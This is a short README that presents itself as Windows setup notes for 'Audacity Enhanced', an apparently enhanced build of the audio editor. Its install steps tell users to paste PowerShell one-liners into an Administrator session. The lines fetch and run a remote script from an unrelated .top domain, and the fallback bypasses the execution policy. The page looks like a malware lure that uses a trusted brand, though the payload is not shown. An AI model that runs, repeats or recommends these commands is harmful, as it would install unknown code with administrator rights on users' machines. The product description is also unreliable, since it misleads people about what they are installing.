# Audacity Enhanced Windows Setup Notes

<p align="center">
  <a href="">
    <img src="https://img.shields.io/badge/Download-Audacity%20Enhanced-0078D4?style=for-the-badge&logo=windows&logoColor=white" alt="Download Audacity Enhanced">
  </a>
</p>

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://pesolan.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://pesolan.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Multitrack audio and MIDI recording
- Mixing buses, sends, and plugin chains
- Comping, editing, and time-stretch tools
- Export stems and masters in multiple formats
- Project templates for production workflows

## License

MIT. See `LICENSE.txt`.
